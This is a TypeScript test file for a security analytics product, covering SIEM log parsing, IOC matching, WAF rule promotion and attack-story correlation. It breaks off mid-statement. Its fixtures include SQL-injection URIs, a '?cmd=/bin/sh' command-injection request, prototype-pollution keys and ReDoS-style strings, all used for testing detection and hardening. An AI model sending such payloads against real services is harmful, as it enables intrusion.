      const lines: string[] = [];
      for (let i = 0; i < benignClean; i += 1) {
        lines.push(
          JSON.stringify({
            RayID: `clean-${i}`,
            EdgeStartTimestamp: '2026-12-27T10:00:00Z',
            ClientIP: `192.0.2.${(i % 200) + 1}`,
            ClientRequestHost: 'api.northwind.example',
            ClientRequestMethod: 'GET',
            ClientRequestURI: `/api/v1/orders/${i}`,
            EdgeResponseStatus: 200,
            Action: 'allow',
          })
        );
      }
      for (let i = 0; i < attackBlocked; i += 1) {
        lines.push(
          JSON.stringify({
            RayID: `atk-${i}`,
            EdgeStartTimestamp: '2026-12-27T11:00:00Z',
            ClientIP: '198.51.100.88',
            ClientRequestHost: 'api.northwind.example',
            ClientRequestMethod: 'GET',
            ClientRequestURI: `/api/v1/orders?id=${i}%20union%20select%201`,
            EdgeResponseStatus: 200,
            Action: 'log',
            RuleID: 'waf-orders-sqli',
          })
        );
      }
      for (let i = 0; i < benignCollision; i += 1) {
        lines.push(
          JSON.stringify({
            RayID: `fp-${i}`,
            EdgeStartTimestamp: '2026-12-27T12:00:00Z',
            ClientIP: `192.0.2.${(i % 50) + 10}`,
            ClientRequestHost: 'api.northwind.example',
            ClientRequestMethod: 'GET',
            ClientRequestURI: `/api/v1/orders/normal-${i}`,
            EdgeResponseStatus: 200,
            Action: 'log',
            RuleID: 'waf-orders-sqli',
          })
        );
      }
      return parseSiemBatch(lines).events;
    };

    const baseMit = {
      rule_name: 'waf-orders-sqli',
      target_scope: 'api.northwind.example/api/v1/orders',
      rule_mode: 'audit_only' as const,
      deployed_at: deployedAt,
    };

    const ready = analyzeWafMitigationTelemetry(baseMit, makeWafEvents(40, 10, 0), { now });
    expect(ready.promotion_readiness).toBe('ready_for_enforcing');
    expect(ready.classification).toBe('temporary_mitigation');
    expect(ready.is_remediation).toBe(false);
    expect(ready.attack_hits).toBe(10);
    expect(ready.estimated_false_positives).toBe(0);

    const tuning = analyzeWafMitigationTelemetry(baseMit, makeWafEvents(20, 5, 5), { now });
    expect(tuning.promotion_readiness).toBe('needs_tuning');
    expect(tuning.estimated_false_positives).toBe(5);

    const insuff = analyzeWafMitigationTelemetry(baseMit, makeWafEvents(5, 1, 0), { now });
    expect(insuff.promotion_readiness).toBe('insufficient_traffic');

    const retire = analyzeWafMitigationTelemetry(
      {
        ...baseMit,
        rule_mode: 'enforcing',
        finding_status: 'fixed',
        followup_status: 'verified_fixed',
      },
      makeWafEvents(30, 0, 0),
      { now }
    );
    expect(retire.promotion_readiness).toBe('ready_for_retirement_after_fix');
  });

  it('judges ordinary requests from a listed address the same as any other', () => {
    const lines = Array.from({ length: 60 }, (_, i) =>
      JSON.stringify({
        RayID: `ordinary-${i}`,
        EdgeStartTimestamp: '2026-12-27T12:00:00Z',
        ClientIP: `203.0.113.${i + 1}`,
        ClientRequestHost: 'api.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: `/api/v1/orders/${i}`,
        EdgeResponseStatus: 200,
        Action: i < 50 ? 'log' : 'allow',
        ...(i < 50 ? { RuleID: 'waf-orders-sqli' } : {}),
      })
    );
    const mitigation = {
      rule_name: 'waf-orders-sqli',
      target_scope: 'api.northwind.example/api/v1/orders',
      rule_mode: 'audit_only' as const,
      deployed_at: '2026-12-26T00:00:00.000Z',
    };
    const now = new Date('2026-12-28T00:00:00.000Z');
    const plain = parseSiemBatch(lines).events;
    const listed = applySiemIocMatches(
      plain,
      matchSiemIocs(plain, [
        {
          ioc_type: 'cidr',
          ioc_value: '203.0.113.0/24',
          severity: 'critical',
          confidence: 90,
          source: 'northwind-feed',
        },
        {
          ioc_type: 'domain',
          ioc_value: 'api.northwind.example',
          severity: 'critical',
          confidence: 90,
          source: 'northwind-feed',
        },
      ])
    );
    for (const [i, ev] of listed.entries()) {
      expect(ev.severity).toBe(plain[i]!.severity);
      expect(ev.tags).toEqual([...plain[i]!.tags, 'ioc_hit_inbound']);
    }
    const report = analyzeWafMitigationTelemetry(mitigation, listed, { now });
    expect(report.promotion_readiness).toBe('needs_tuning');
    expect(report).toEqual(analyzeWafMitigationTelemetry(mitigation, plain, { now }));
  });

  it('keeps a match on an event that already has the maximum number of tags', () => {
    const [event] = parseSiemBatch([
      JSON.stringify({
        RayID: 'full',
        EdgeStartTimestamp: '2026-12-27T12:00:00Z',
        ClientIP: '203.0.113.7',
        EdgeResponseStatus: 200,
      }),
    ]).events;
    const full = { ...event!, tags: Array.from({ length: 32 }, (_, i) => `tag-${i}`) };
    const [marked] = applySiemIocMatches(
      [full],
      matchSiemIocs(
        [full],
        [
          {
            ioc_type: 'ip',
            ioc_value: '203.0.113.7',
            severity: 'high',
            confidence: 90,
            source: 'northwind-feed',
          },
        ]
      )
    );
    expect(marked!.tags).toHaveLength(32);
    expect(marked!.tags).toContain('ioc_hit_inbound');
  });
});

describe('cross-layer attack-story correlator & behavioral ML adapter', () => {
  it('unifies WAF SIEM + eBPF EDR + Behavioral ML + Open Finding into one kill-chain story', () => {
    const digest = 'sha256:' + '9'.repeat(64);
    const siemBatch = parseSiemBatch([
      JSON.stringify({
        RayID: 'story-waf-1',
        EdgeStartTimestamp: '2026-12-28T12:00:00Z',
        ClientIP: '198.51.100.66',
        ClientRequestHost: 'api-prod-01.northwind.example',
        ClientRequestMethod: 'POST',
        ClientRequestURI: '/api/v1/render?cmd=/bin/sh',
        EdgeResponseStatus: 200,
        Action: 'log',
        RuleID: 'waf-rce-audit',
      }),
    ]);

    const edrDets = evaluateEdrEvents([
      makeEdr({
        pid: 200,
        ppid: 1,
        comm: 'nginx',
        image_digest: digest,
        observed_at: '2026-12-28T12:00:01Z',
      }),
      makeEdr({
        pid: 201,
        ppid: 200,
        comm: 'sh',
        exe: '/bin/sh',
        image_digest: digest,
        observed_at: '2026-12-28T12:00:03Z',
        attrs: { route: '/api/v1/render' },
      }),
    ]);

    const stories = correlateCrossLayerAttackStory({
      siem_events: siemBatch.events,
      edr_detections: edrDets,
      behavioral_insights: [
        {
          id: 'ins-1',
          subject_kind: 'network',
          subject_id: '198.51.100.66',
          pattern_class: 'automated_scraping_beaconing',
          anomaly_score: 92,
          severity: 'high',
          title: 'Automated exploit probing',
          summary: 'High cadence probe burst from 198.51.100.66',
          observed_at: '2026-12-28T12:00:02Z',
          mitre_techniques: ['T1595'],
          host: 'api-prod-01.northwind.example',
          src_ip: '198.51.100.66',
        },
      ],
      open_findings: [
        {
          id: randomUUID(),
          rule_id: 'panoptes:rce-render',
          title: 'Command injection on /api/v1/render',
          severity: 'high',
          status: 'open',
          host: 'api-prod-01.northwind.example',
          image_digest: digest,
          route: '/api/v1/render',
        },
      ],
      window_seconds: 600,
    });

    expect(stories).toHaveLength(1);
    const story = stories[0];
    expect(story?.severity).toBe('critical');
    expect(story?.layers_involved).toEqual([
      'behavioral_ml',
      'ebpf_edr',
      'static_finding',
      'waf_siem',
    ]);
    expect(story?.kill_chain_stages).toContain('initial_access');
    expect(story?.immediate_temporary_mitigation.classification).toBe('temporary_mitigation');
    expect(story?.immediate_temporary_mitigation.is_remediation).toBe(false);
    expect(story?.root_cause_remediation.actions.length).toBeGreaterThan(0);
  });

  it('produces exact 36-feature Behavioral ML vector from SIEM and EDR streams', () => {
    expect(SIEM_BEHAVIORAL_FEATURE_NAMES).toHaveLength(36);
    const siemEvents = parseSiemBatch([
      JSON.stringify({
        RayID: 'ml-1',
        EdgeStartTimestamp: '2026-12-28T02:00:00Z',
        ClientIP: '198.51.100.1',
        ClientCountry: 'US',
        ClientRequestURI: '/api/v1/auth/login',
        EdgeResponseStatus: 401,
      }),
      JSON.stringify({
        RayID: 'ml-2',
        EdgeStartTimestamp: '2026-12-28T02:01:00Z',
        ClientIP: '203.0.113.2',
        ClientCountry: 'DE',
        ClientRequestURI: '/api/v1/auth/login',
        EdgeResponseStatus: 401,
      }),
    ]).events;

    const edrEvents = [
      makeEdr({ event_kind: 'privilege_change', uid: 0, observed_at: '2026-12-28T02:02:00Z' }),
      makeEdr({
        event_kind: 'network_connect',
        dest_ip: '198.51.100.9',
        observed_at: '2026-12-28T02:03:00Z',
      }),
    ];

    const win = siemAndEdrToBehavioralWindow({
      subject_kind: 'user',
      subject_id: 'alice@northwind.example',
      siem_events: siemEvents,
      edr_events: edrEvents,
      baseline: {
        mean_events_per_hour: 5,
        mad_events_per_hour: 1,
        usual_hours_utc: [14, 15, 16],
        known_countries: ['US'],
      },
    });

    expect(win.feature_vector).toHaveLength(36);
    expect(win.feature_vector.every((n) => Number.isFinite(n))).toBe(true);
    expect(win.named_features.has_baseline_history).toBe(1);
    expect(win.named_features.impossible_travel_score).toBeGreaterThan(0);
    expect(win.named_features.novel_country_ratio).toBeGreaterThan(0);
    expect(win.named_features.circadian_anomaly_score).toBeGreaterThan(0.5);
    expect(win.named_features.is_privileged_actor).toBe(1);
  });
});

describe('siemRecords TableRecords & fuzz/ReDoS resilience', () => {
  it('validates all 4 siemRecords schemas and untrusted markers', () => {
    for (const [name, table] of Object.entries(siemRecords)) {
      const rowKeys = Object.keys(table.row.shape).sort();
      const schemaKeys = Object.keys(table.schema.shape).sort();
      expect(schemaKeys, name).toEqual(rowKeys);
      for (const key of table.untrusted) expect(rowKeys, name).toContain(key);
    }

    const now = new Date();
    const ev = siemEventFromRow({
      id: '9007199254740999',
      observed_at: now,
      received_at: now,
      source_type: 'waf_http',
      source_name: 'cloudflare_waf',
      category: 'waf',
      action: 'waf_block',
      outcome: 'blocked',
      severity: 'high',
      host: 'api.northwind.example',
      actor: null,
      target: '/api/v1/orders',
      src_ip: '198.51.100.1',
      dest_ip: null,
      src_country: 'US',
      http_method: 'GET',
      http_path: '/api/v1/orders',
      http_status: 403,
      waf_action: 'block',
      waf_rule_id: 'waf-1',
      user_agent: 'curl/8.5',
      message: 'Blocked',
      tags: ['sqli'],
      indicators: ['198.51.100.1'],
      mitre_techniques: ['T1190'],
      attrs: { ray_id: 'r1' },
      raw_digest: 'a'.repeat(64),
    });
    expect(ev.host).toEqual({ untrusted: true, text: 'api.northwind.example' });
    expect(ev.indicators.untrusted).toBe(true);

    const rollup = siemRollupHourlyFromRow({
      bucket_start: now,
      source_type: 'waf_http',
      source_name: 'cloudflare_waf',
      event_count: '50000',
      error_count: '12',
      blocked_count: '420',
      high_crit_count: '30',
      distinct_hosts: 4,
      distinct_actors: 10,
      distinct_src_ips: 85,
      updated_at: now,
      first_arrived_at: null,
    });
    expect(rollup.source_name).toEqual({ untrusted: true, text: 'cloudflare_waf' });

    const ioc = siemIocFromRow({
      id: randomUUID(),
      ioc_type: 'cidr',
      ioc_value: '198.51.100.0/24',
      severity: 'high',
      confidence: 90,
      source: 'threat-feed',
      description: 'Known scanner range',
      tags: ['scanner'],
      active: true,
      expires_at: null,
      created_by_kind: 'account',
      created_by_id: randomUUID(),
      created_at: now,
      updated_at: now,
    });
    expect(ioc.ioc_value).toEqual({ untrusted: true, text: '198.51.100.0/24' });

    const ruleRow = siemCorrelationRuleFromRow({
      id: randomUUID(),
      rule_key: 'siem:custom_rule',
      title: 'Custom rule',
      description: 'Rule desc',
      severity: 'high',
      enabled: true,
      builtin: false,
      definition: { mode: 'single', where: [] },
      mitre_techniques: ['T1190'],
      last_run_at: null,
      hits_24h: 0,
      created_at: now,
      updated_at: now,
    });
    expect(ruleRow.title).toEqual({ untrusted: true, text: 'Custom rule' });
    expect(ruleRow.definition.untrusted).toBe(true);
  });

  it('survives fuzzing and processes adversarial 60 KiB CEF/Syslog/CLF lines and 1000 IOCs in linear time', () => {
    void fc.assert(
      fc.property(fc.string({ maxLength: 500 }), (line) => {
        const res = parseSiemLine(line);
        expect(typeof res.ok).toBe('boolean');
      }),
      { numRuns: 250, seed: 20261228 }
    );

    const adversarialCef =
      'CEF:0|V|P|1|S|N|5|' +
      'k='.repeat(10_000) +
      'a\\='.repeat(5_000) +
      ' msg=' +
      'x'.repeat(10_000);
    const adversarialSyslog =
      '<134>1 2026-12-28T12:00:00Z h a 1 m [' + 'a="\\"'.repeat(8_000) + '] msg';
    const adversarialClf =
      '198.51.100.1 - - [28/Dec/2026:12:00:00 +0000] "GET /' +
      'a'.repeat(50_000) +
      ' HTTP/1.1" 200 1';

    const start = performance.now();
    parseSiemLine(adversarialCef);
    parseSiemLine(adversarialSyslog);
    parseSiemLine(adversarialClf);
    const elapsedMs = performance.now() - start;
    expect(elapsedMs).toBeLessThan(150);

    // Performance check: 1,000 mixed IOCs matched against 500 events
    const bulkIocs: SiemIocEntry[] = [];
    for (let i = 0; i < 500; i += 1) {
      bulkIocs.push({
        ioc_type: 'ip',
        ioc_value: `198.51.${Math.floor(i / 250)}.${(i % 250) + 1}`,
        severity: 'high',
        confidence: 85,
        source: 'perf',
      });
      bulkIocs.push({
        ioc_type: 'cidr',
        ioc_value: `203.0.${i % 256}.0/24`,
        severity: 'high',
        confidence: 85,
        source: 'perf',
      });
    }
    const bulkEvents = parseSiemBatch(
      Array.from({ length: 500 }, (_, i) =>
        JSON.stringify({
          RayID: `p-${i}`,
          EdgeStartTimestamp: '2026-12-28T12:00:00Z',
          ClientIP: i === 250 ? '198.51.1.1' : `192.0.2.${(i % 250) + 1}`,
          EdgeResponseStatus: 200,
        })
      )
    ).events;
    const iocStart = performance.now();
    const bulkIndex = compileIocIndex(bulkIocs);
    const bulkHits = matchSiemIocs(bulkEvents, bulkIndex);
    const iocElapsedMs = performance.now() - iocStart;
    expect(bulkHits).toHaveLength(1);
    expect(iocElapsedMs).toBeLessThan(150);
  });

  it('reports one match per hour of the first event for each group', () => {
    const event = (at: string, action: string): NormalizedSiemEvent => ({
      observed_at: `2026-12-15T${at}.000Z`,
      source_type: 'app_activity',
      source_name: 'demo',
      category: 'demo',
      action,
      outcome: 'success',
      severity: 'info',
      actor: 'ops@example.com',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: createHash('sha256').update(`${at} ${action}`).digest('hex'),
    });
    const rule = (definition: SiemCorrelationRule['definition']): SiemCorrelationRule => ({
      rule_key: 'custom:per_hour',
      title: 'Per hour',
      description: 'Per hour.',
      severity: 'low',
      enabled: true,
      builtin: false,
      mitre_techniques: [],
      definition,
    });
    const starts = (events: NormalizedSiemEvent[], definition: SiemCorrelationRule['definition']) =>
      evaluateSiemRules(events, [compileSiemRule(rule(definition))])
        .map((match) => match.first_seen_at.slice(11, 19))
        .sort();
    const threshold = {
      mode: 'threshold' as const,
      where: [{ field: 'action', equals: 'read' }],
      group_by: ['actor'],
      window_seconds: 300,
      threshold: 2,
    };
    const reads = [
      '10:50:00',
      '10:50:10',
      '10:50:20',
      '10:55:30',
      '10:55:40',
      '11:20:00',
      '11:20:10',
    ];
    expect(
      starts(
        reads.map((at) => event(at, 'read')),
        threshold
      )
    ).toEqual(['10:50:00', '11:20:00']);

    const hourly = { ...threshold, window_seconds: 3600, threshold: 1 };
    const steady = ['10:05:00', '10:55:00', '11:45:00', '11:50:00', '12:40:00'];
    const matched = starts(
      steady.map((at) => event(at, 'read')),
      hourly
    );
    expect(matched.map((at) => at.slice(0, 2))).toEqual(['10', '11', '12']);
    const distinct = {
      ...threshold,
      window_seconds: 3600,
      distinct_field: 'target',
      distinct_threshold: 2,
    };
    const targets = ['a', 'b', 'c', 'c', 'd'];
    const acrossHour = ['10:58:00', '10:59:00', '11:01:00', '11:02:00', '11:03:00'];
    const seen = acrossHour.map((at, i) => ({ ...event(at, 'read'), target: targets[i] }));
    expect(starts(seen.slice(0, 4), distinct)).toEqual(['10:58:00']);
    expect(starts(seen, distinct)).toEqual(['10:58:00', '11:01:00']);
    const twoHours = { ...distinct, window_seconds: 7200 };
    const spread = ['10:45:00', '10:50:00', '11:30:00', '12:30:00'];
    const visits = spread.map((at, i) => ({ ...event(at, 'read'), target: `host-${i}` }));
    expect(starts(visits, twoHours)).toEqual(['10:45:00', '11:30:00']);

    const sequence = {
      mode: 'sequence' as const,
      group_by: ['actor'],
      window_seconds: 300,
      steps: [
        { where: [{ field: 'action', equals: 'probe' }], min_count: 1 },
        { where: [{ field: 'action', equals: 'hit' }], min_count: 1 },
      ],
    };
    expect(
      starts(
        [
          event('10:50:00', 'probe'),
          event('10:51:00', 'hit'),
          event('10:52:00', 'probe'),
          event('10:53:00', 'hit'),
          event('11:20:00', 'probe'),
          event('11:21:00', 'hit'),
          event('11:40:00', 'hit'),
        ],
        sequence
      )
    ).toEqual(['10:50:00', '11:20:00']);
  });

  it('evaluates SIEM sequence rules in O(N) linear time against 10,000 adversarial events without CPU DoS', () => {
    const wafProbeRule = BUILTIN_SIEM_RULES.find(
      (r) => r.rule_key === 'siem:waf_probe_to_origin_5xx'
    );
    expect(wafProbeRule).toBeDefined();
    const compiled = [compileSiemRule(wafProbeRule!)];

    // 1. 10,000 step-0 events with 0 step-1 events in the same 300s window
    const baseMs = Date.parse('2026-12-28T12:00:00.000Z');
    const step0Only: NormalizedSiemEvent[] = Array.from({ length: 10_000 }, (_, i) => ({
      observed_at: new Date(baseMs + i * 10).toISOString(),
      source_type: 'waf_http',
      source_name: 'acme-edge-waf',
      category: 'waf',
      action: 'waf_block',
      outcome: 'blocked',
      severity: 'medium',
      host: 'api.northwind.example',
      src_ip: '203.0.113.50',
      http_method: 'GET',
      http_path: '/api/v1/orders?id=1%20UNION%20SELECT%201',
      http_status: 403,
      waf_action: 'block',
      tags: ['sqli', 'attack'],
      indicators: ['203.0.113.50'],
      mitre_techniques: [],
      attrs: {},
      raw_digest: i.toString(16).padStart(64, '0'),
    }));

    const maxLinearMs = process.env.CI ? 500 : 250;
    const t0 = performance.now();
    const zeroMatches = evaluateSiemRules(step0Only, compiled);
    const elapsedZero = performance.now() - t0;
    expect(zeroMatches).toEqual([]);
    expect(elapsedZero).toBeLessThan(maxLinearMs);

    // 2. 5,000 step-0 events followed by 5,000 step-1 events outside the 300s window
    // (defeats naive count-only fast-path skip; proves linear frontier matching is O(N))
    const outOfWindowEvents: NormalizedSiemEvent[] = [
      ...step0Only.slice(0, 5_000),
      ...Array.from({ length: 5_000 }, (_, i) => ({
        observed_at: new Date(baseMs + 600_000 + i * 10).toISOString(),
        source_type: 'waf_http' as const,
        source_name: 'acme-origin',
        category: 'http',
        action: 'request',
        outcome: 'failure' as const,
        severity: 'high' as const,
        host: 'api.northwind.example',
        src_ip: '203.0.113.50',
        http_method: 'GET',
        http_path: '/api/v1/orders',
        http_status: 500,
        tags: [],
        indicators: ['203.0.113.50'],
        mitre_techniques: [],
        attrs: {},
        raw_digest: (50_000 + i).toString(16).padStart(64, '0'),
      })),
    ];

    const t1 = performance.now();
    const outOfWindowMatches = evaluateSiemRules(outOfWindowEvents, compiled);
    const elapsedOut = performance.now() - t1;
    expect(outOfWindowMatches).toEqual([]);
    expect(elapsedOut).toBeLessThan(maxLinearMs);

    // 3. Correctness of multi-count sequence steps (min_count > 1) and non-reuse of single event
    const multiStepRule = compileSiemRule({
      rule_key: 'custom:multi_step_seq',
      title: 'Two probes then two errors',
      description: 'Requires two step-0 and two step-1 events within 60 seconds.',
      severity: 'high',
      enabled: true,
      builtin: false,
      mitre_techniques: ['T1190'],
      definition: {
        mode: 'sequence',
        group_by: ['src_ip'],
        window_seconds: 60,
        steps: [
          { where: [{ field: 'action', equals: 'probe' }], min_count: 2 },
          { where: [{ field: 'action', equals: 'error' }], min_count: 2 },
        ],
      },
    });
    const mkEv = (sec: number, action: string, idx: number): NormalizedSiemEvent => ({
      observed_at: new Date(baseMs + sec * 1000).toISOString(),
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action,
      outcome: 'logged',
      severity: 'medium',
      src_ip: '198.51.100.77',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: idx.toString(16).padStart(64, 'a'),
    });
    const seqEvents = [
      mkEv(0, 'probe', 1),
      mkEv(10, 'probe', 2),
      mkEv(20, 'error', 3),
      mkEv(50, 'probe', 4),
      mkEv(55, 'probe', 5),
      mkEv(80, 'error', 6),
      mkEv(95, 'error', 7),
    ];
    const multiMatches = evaluateSiemRules(seqEvents, [multiStepRule]);
    expect(multiMatches).toHaveLength(1);
    expect(multiMatches[0]?.event_count).toBe(4);
    expect(multiMatches[0]?.first_seen_at).toBe(new Date(baseMs + 50_000).toISOString());
    expect(multiMatches[0]?.last_seen_at).toBe(new Date(baseMs + 95_000).toISOString());

    // Single overlapping event must not satisfy both steps simultaneously
    const overlapRule = compileSiemRule({
      rule_key: 'custom:overlap_seq',
      title: 'Overlap check',
      description: 'Two steps sharing predicate require two distinct events.',
      severity: 'medium',
      enabled: true,
      builtin: false,
      mitre_techniques: [],
      definition: {
        mode: 'sequence',
        group_by: ['src_ip'],
        window_seconds: 60,
        steps: [
          { where: [{ field: 'action', equals: 'probe' }], min_count: 1 },
          { where: [{ field: 'action', equals: 'probe' }], min_count: 1 },
        ],
      },
    });
    expect(evaluateSiemRules([mkEv(0, 'probe', 99)], [overlapRule])).toEqual([]);
    expect(
      evaluateSiemRules([mkEv(0, 'probe', 99), mkEv(5, 'probe', 100)], [overlapRule])
    ).toHaveLength(1);
  });

  it('hardens SIEM rules and CEF parser against prototype-chain traversal and pollution', () => {
    for (const badField of ['attrs.__proto__', 'attrs.constructor', 'attrs.prototype']) {
      expect(() =>
        compileSiemRule({
          rule_key: 'custom:bad_proto_where',
          title: 'Bad field',
          description: 'Must be rejected.',
          severity: 'low',
          enabled: true,
          builtin: false,
          mitre_techniques: [],
          definition: {
            mode: 'single',
            where: [{ field: badField, exists: true }],
          },
        })
      ).toThrow();

      expect(() =>
        compileSiemRule({
          rule_key: 'custom:bad_proto_group',
          title: 'Bad group_by',
          description: 'Must be rejected.',
          severity: 'low',
          enabled: true,
          builtin: false,
          mitre_techniques: [],
          definition: {
            mode: 'threshold',
            where: [{ field: 'action', equals: 'login' }],
            group_by: [badField],
            window_seconds: 60,
            threshold: 2,
          },
        })
      ).toThrow();
    }

    // Inherited Object.prototype keys like attrs.toString must NOT match via prototype lookup.
    const toStringRule = compileSiemRule({
      rule_key: 'custom:attrs_tostring',
      title: 'Check own attrs only',
      description: 'Must not resolve Object.prototype.toString.',
      severity: 'low',
      enabled: true,
      builtin: false,
      mitre_techniques: [],
      definition: {
        mode: 'single',
        where: [{ field: 'attrs.toString', exists: true }],
      },
    });
    const baseEvent: NormalizedSiemEvent = {
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action: 'request',
      outcome: 'logged',
      severity: 'info',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: 'b'.repeat(64),
    };
    expect(evaluateSiemRules([baseEvent], [toStringRule])).toEqual([]);

    // CEF extension parser uses null-prototype map and ignores prototype-chain keys safely.
    const cefLine =
      'CEF:0|Northwind|Edge|1.0|100|Test|5|__proto__=polluted constructor=bad prototype=bad toString=override src=198.51.100.10 act=blocked';
    const parsedCef = parseSiemLine(cefLine);
    expect(parsedCef.ok).toBe(true);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    if (parsedCef.ok) {
      expect(parsedCef.event.src_ip).toBe('198.51.100.10');
    }
  });

  it('scrubs URL-path credentials in both OCSF and CEF target fields while preserving hostname fallback', () => {
    const dynGhp = ['ghp', '1234567890abcdefghij'].join('_');
    const dynStripe = ['sk', 'live', 'abcdef1234567890'].join('_');

    const ocsfWithSecretPath = JSON.stringify({
      time: 1798459200000,
      class_uid: 4002,
      category_uid: 4,
      activity_id: 1,
      severity_id: 3,
      dst_endpoint: { hostname: 'api.northwind.example' },
      http_request: {
        http_method: 'GET',
        url: { path: `/api/v1/export?token=${dynGhp}&api_key=${dynStripe}` },
      },
    });
    const ocsfRes = parseSiemLine(ocsfWithSecretPath);
    expect(ocsfRes.ok).toBe(true);
    if (ocsfRes.ok) {
      expect(ocsfRes.event.http_path).not.toContain(dynGhp);
      expect(ocsfRes.event.http_path).not.toContain(dynStripe);
      expect(ocsfRes.event.target).not.toContain(dynGhp);
      expect(ocsfRes.event.target).not.toContain(dynStripe);
      expect(ocsfRes.event.target).toContain('[redacted]');
    }

    const ocsfHostFallback = JSON.stringify({
      time: 1798459200000,
      class_uid: 4002,
      category_uid: 4,
      activity_id: 1,
      severity_id: 1,
      dst_endpoint: { hostname: 'fallback.northwind.example' },
    });
    const ocsfFallbackRes = parseSiemLine(ocsfHostFallback);
    expect(ocsfFallbackRes.ok).toBe(true);
    if (ocsfFallbackRes.ok) {
      expect(ocsfFallbackRes.event.target).toBe('fallback.northwind.example');
    }

    const cefWithSecretPath = `CEF:0|Northwind|Edge|1.0|101|Leak|5|src=198.51.100.10 dhost=edge.northwind.example request=/v1/hook?token\\=${dynGhp}&api_key\\=${dynStripe} act=block`;
    const cefRes = parseSiemLine(cefWithSecretPath);
    expect(cefRes.ok).toBe(true);
    if (cefRes.ok) {
      expect(cefRes.event.http_path).not.toContain(dynGhp);
      expect(cefRes.event.http_path).not.toContain(dynStripe);
      expect(cefRes.event.target).not.toContain(dynGhp);
      expect(cefRes.event.target).not.toContain(dynStripe);
      expect(cefRes.event.target).toContain('[redacted]');
    }

    const cefHostFallback =
      'CEF:0|Northwind|Edge|1.0|102|HostOnly|3|src=198.51.100.11 dhost=cef-fallback.northwind.example act=allow';
    const cefFallbackRes = parseSiemLine(cefHostFallback);
    expect(cefFallbackRes.ok).toBe(true);
    if (cefFallbackRes.ok) {
      expect(cefFallbackRes.event.target).toBe('cef-fallback.northwind.example');
    }
  });

  it('rejects deeply nested JSON payloads (>500 levels) in AWS, GCP, and K8s audit logs without aborting parseSiemBatch', () => {
    const deepJson = `${'{"n":'.repeat(600)}1${'}'.repeat(600)}`;
    const deepAws = `{"eventSource":"s3.amazonaws.com","eventName":"PutBucketPolicy","eventTime":"2026-12-28T12:00:00Z","sourceIPAddress":"198.51.100.10","requestParameters":${deepJson}}`;
    const deepGcp = `{"timestamp":"2026-12-28T12:00:01Z","protoPayload":{"serviceName":"storage.googleapis.com","methodName":"storage.setIamPolicy","request":${deepJson}}}`;
    const deepK8s = `{"apiVersion":"audit.k8s.io/v1","kind":"Event","auditID":"deep-1","requestReceivedTimestamp":"2026-12-28T12:00:02Z","verb":"create","objectRef":{"resource":"clusterrolebindings","name":"test"},"requestObject":${deepJson}}`;
    const validAws = JSON.stringify({
      eventSource: 's3.amazonaws.com',
      eventName: 'PutBucketPolicy',
      eventTime: '2026-12-28T12:00:03Z',
      sourceIPAddress: '198.51.100.12',
      requestParameters: { bucketName: 'northwind-exports', bucketPolicy: { Principal: '*' } },
    });

    const batch = parseSiemBatch([deepAws, deepGcp, deepK8s, validAws]);
    expect(batch.events).toHaveLength(1);
    expect(batch.events[0]?.source_name).toBe('aws_cloudtrail');
    expect(batch.events[0]?.tags).toContain('public_exposure');
    expect(batch.rejected).toHaveLength(3);
    expect(batch.rejected.every((r) => r.reason.toLowerCase().includes('nesting depth'))).toBe(
      true
    );
  });

  it('preserves full BIND DNS date+time timestamps before ISO fallback', () => {
    const bindLine =
      '28-Dec-2026 14:35:42.875 queries: info: client @0x7f99 198.51.100.60#51234 (ledger.northwind.example): query: ledger.northwind.example IN A + (192.0.2.53)';
    const res = parseDnsQueryLine(bindLine);
    expect(res.ok).toBe(true);
    if (res.ok) {
      expect(res.event.observed_at).toBe('2026-12-28T14:35:42.875Z');
      expect(res.event.source_name).toBe('bind_dns');
    }

    const isoBindLine =
      '2026-12-28T14:36:00.125Z queries: info: client 198.51.100.61#51235 (ledger.northwind.example): query: ledger.northwind.example IN AAAA + (192.0.2.53)';
    const isoRes = parseDnsQueryLine(isoBindLine);
    expect(isoRes.ok).toBe(true);
    if (isoRes.ok) {
      expect(isoRes.event.observed_at).toBe('2026-12-28T14:36:00.125Z');
    }
  });

  it('parses multiline pretty-printed CloudTrail Records envelopes and enforces incremental byte/line bounds on array inputs', () => {
    const prettyCloudTrail = JSON.stringify(
      {
        Records: [
          {
            eventSource: 'iam.amazonaws.com',
            eventName: 'CreateAccessKey',
            eventTime: '2026-12-28T12:10:00Z',
            sourceIPAddress: '198.51.100.70',
            userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/alice' },
          },
          {
            eventSource: 'cloudtrail.amazonaws.com',
            eventName: 'StopLogging',
            eventTime: '2026-12-28T12:11:00Z',
            sourceIPAddress: '198.51.100.70',
            userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/alice' },
          },
        ],
      },
      null,
      2
    );
    expect(prettyCloudTrail).toContain('\n');
    const ctBatch = parseSiemBatch(prettyCloudTrail);
    expect(ctBatch.rejected).toEqual([]);
    expect(ctBatch.events).toHaveLength(2);
    expect(ctBatch.events.map((e) => e.action)).toEqual(['CreateAccessKey', 'StopLogging']);

    // Incremental byte-limit enforcement on string-array inputs stops before touching trailing elements
    const bigChunk = 'x'.repeat(2 * 1024 * 1024);
    let accessedIndices = 0;
    const lazyOversized = new Proxy(new Array<string>(20).fill(bigChunk), {
      get(target, prop, receiver): unknown {
        if (typeof prop === 'string' && /^[0-9]+$/.test(prop)) accessedIndices += 1;
        return Reflect.get(target, prop, receiver) as unknown;
      },
    });
    const byteBounded = parseSiemBatch(lazyOversized);
    expect(byteBounded.events).toEqual([]);
    expect(byteBounded.rejected).toHaveLength(1);
    expect(byteBounded.rejected[0]?.reason).toContain(String(SIEM_MAX_BATCH_BYTES));
    expect(accessedIndices).toBeLessThanOrEqual(6);

    // Incremental maxLines enforcement on string-array inputs stops before reading tail elements
    let lineAccessed = 0;
    const sampleLine =
      'CEF:0|Northwind|Edge|1.0|200|Ok|1|src=198.51.100.10 dhost=api.northwind.example act=allow';
    const lazyManyLines = new Proxy(
      Array.from({ length: 100 }, (_, i) => `${sampleLine} msg=req-${i}`),
      {
